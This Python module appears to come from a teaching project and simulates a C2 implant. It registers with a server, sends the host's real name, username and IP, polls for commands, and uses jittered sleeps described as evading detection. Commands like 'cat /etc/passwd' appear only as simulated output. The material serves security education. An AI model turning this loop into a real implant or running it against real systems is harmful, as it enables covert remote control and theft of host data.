"""
modules/agent.py - Simulated C2 agent (compromised machine)

LESSON: In real attacks, after initial compromise the attacker
drops a small program called an "agent", "beacon", or "implant"
on the victim machine. This program:

1. BEACONS HOME - periodically contacts the C2 server
   "Hey, I'm still alive, any commands for me?"

2. EXECUTES COMMANDS - runs whatever the operator sends
   "Run this PowerShell script"
   "Take a screenshot"
   "Dump credentials"

3. STAYS HIDDEN - avoids detection
   Sleeps randomly to avoid pattern detection
   Uses HTTPS to blend with normal traffic
   Clears its own logs

REAL C2 FRAMEWORKS you'll encounter in your career:
  Cobalt Strike  - most popular commercial C2 ($3,500/year)
  Metasploit     - open source, meterpreter payload
  Sliver         - open source Go-based C2
  Havoc          - modern open source C2

HOW BEACONING WORKS:
  Agent wakes up → HTTP GET to C2 → gets command → executes → 
  HTTP POST results back → sleeps → repeat

We simulate this entire loop safely using Python requests.
No real malware, no real exploitation.
"""

import requests
import json
import time
import random
import platform
import socket
import os
from datetime import datetime
from colorama import Fore, Style


class SimulatedAgent:
    """
    Simulates a compromised machine beaconing to C2 server.

    LESSON: Real implants are written in C/C++/Go/Rust to be small
    and hard to detect. We use Python to demonstrate the CONCEPTS
    without creating actual malware.
    """

    def __init__(self, c2_url, agent_id=None, hostname=None):
        self.c2_url    = c2_url.rstrip("/")
        self.agent_id  = agent_id or f"AGENT-{random.randint(1000,9999)}"
        self.hostname  = hostname or socket.gethostname()
        self.os        = platform.system()
        self.username  = os.getenv("USER", "unknown")
        self.running   = False
        self.beacon_interval = 5  # seconds between check-ins

        # Simulated system info an attacker would collect
        self.system_info = {
            "agent_id":  self.agent_id,
            "hostname":  self.hostname,
            "os":        self.os,
            "username":  self.username,
            "ip":        self._get_local_ip(),
            "checkin":   datetime.now().isoformat(),
            "status":    "active",
            "privilege": random.choice(["user", "user", "admin"]),
            "av_present": random.choice([True, False]),
        }

    def _get_local_ip(self):
        """Get local IP address."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:
            return "127.0.0.1"

    def register(self):
        """
        Register this agent with the C2 server.

        LESSON: First contact — the implant announces itself.
        Real implants send system fingerprint data so the operator
        knows exactly what machine they have access to.
        """
        try:
            resp = requests.post(
                f"{self.c2_url}/agent/register",
                json=self.system_info,
                timeout=5
            )
            if resp.status_code == 200:
                print(f"  {Fore.GREEN}[+]{Style.RESET_ALL} "
                      f"Agent {self.agent_id} registered with C2")
                print(f"      Host: {self.hostname} | "
                      f"OS: {self.os} | "
                      f"User: {self.username} | "
                      f"IP: {self.system_info['ip']}")
                return True
        except Exception as e:
            print(f"  {Fore.RED}[-]{Style.RESET_ALL} "
                  f"Could not reach C2: {e}")
        return False

    def beacon(self):
        """
        Single beacon — check in with C2 and get pending commands.

        LESSON: Beaconing is the heartbeat of C2 communication.
        The agent asks "any commands?" and the operator sends tasks.
        The interval (sleep time) is randomized to avoid
        triggering time-based IDS rules.
        """
        try:
            resp = requests.get(
                f"{self.c2_url}/agent/beacon/{self.agent_id}",
                timeout=5
            )
            if resp.status_code == 200:
                data = resp.json()
                commands = data.get("commands", [])

                if commands:
                    print(f"  {Fore.YELLOW}[C2]{Style.RESET_ALL} "
                          f"Received {len(commands)} command(s)")
                    for cmd in commands:
                        self._execute_command(cmd)
                else:
                    print(f"  {Fore.WHITE}[~]{Style.RESET_ALL} "
                          f"{self.agent_id} checked in — "
                          f"no commands [{datetime.now().strftime('%H:%M:%S')}]")
                return True
        except Exception:
            print(f"  {Fore.RED}[!]{Style.RESET_ALL} Beacon failed")
        return False

    def _execute_command(self, command):
        """
        Simulate executing a command and returning results.

        LESSON: Real implants execute actual system commands.
        We SIMULATE the output to demonstrate the concept
        without running anything harmful.
        """
        cmd_type = command.get("type", "shell")
        cmd_data = command.get("command", "")
        cmd_id   = command.get("id", "unknown")

        print(f"  {Fore.RED}[EXEC]{Style.RESET_ALL} "
              f"Executing: {cmd_data}")

        # Simulate command output based on type
        simulated_outputs = {
            "whoami":       f"{self.username}",
            "hostname":     f"{self.hostname}",
            "ifconfig":     f"eth0: {self.system_info['ip']}",
            "ps aux":       "Simulated process list...",
            "ls /etc":      "passwd shadow hosts hostname",
            "cat /etc/passwd": "root:x:0:0:root:/root:/bin/bash\n[truncated]",
            "id":           f"uid=1000({self.username}) gid=1000",
            "uname -a":     f"Linux {self.hostname} 5.15.0",
        }

        output = simulated_outputs.get(
            cmd_data,
            f"[Simulated output for: {cmd_data}]"
        )

        # Send result back to C2
        try:
            requests.post(
                f"{self.c2_url}/agent/result",
                json={
                    "agent_id":  self.agent_id,
                    "command_id": cmd_id,
                    "command":   cmd_data,
                    "output":    output,
                    "timestamp": datetime.now().isoformat()
                },
                timeout=5
            )
            print(f"  {Fore.GREEN}[+]{Style.RESET_ALL} "
                  f"Result sent: {output[:50]}")
        except Exception:
            pass

    def run(self, max_beacons=20):
        """
        Main beacon loop — keep checking in until stopped.

        LESSON: Real implants run forever until:
        - The operator sends a "die" command
        - The machine reboots (unless persistence is set)
        - AV/EDR detects and kills the process
        """
        print(f"\n  {Fore.RED}[C2]{Style.RESET_ALL} "
              f"Agent {self.agent_id} starting beacon loop...")
        print(f"  {Fore.YELLOW}[*]{Style.RESET_ALL} "
              f"Beaconing every {self.beacon_interval}s | "
              f"Press Ctrl+C to stop\n")

        self.running = True
        count = 0

        while self.running and count < max_beacons:
            self.beacon()
            count += 1

            if count < max_beacons:
                # Randomize sleep to evade pattern detection
                jitter = random.uniform(0.5, 1.5)
                sleep_time = self.beacon_interval * jitter
                time.sleep(sleep_time)

        print(f"\n  {Fore.YELLOW}[*]{Style.RESET_ALL} "
              f"Agent completed {count} beacons")
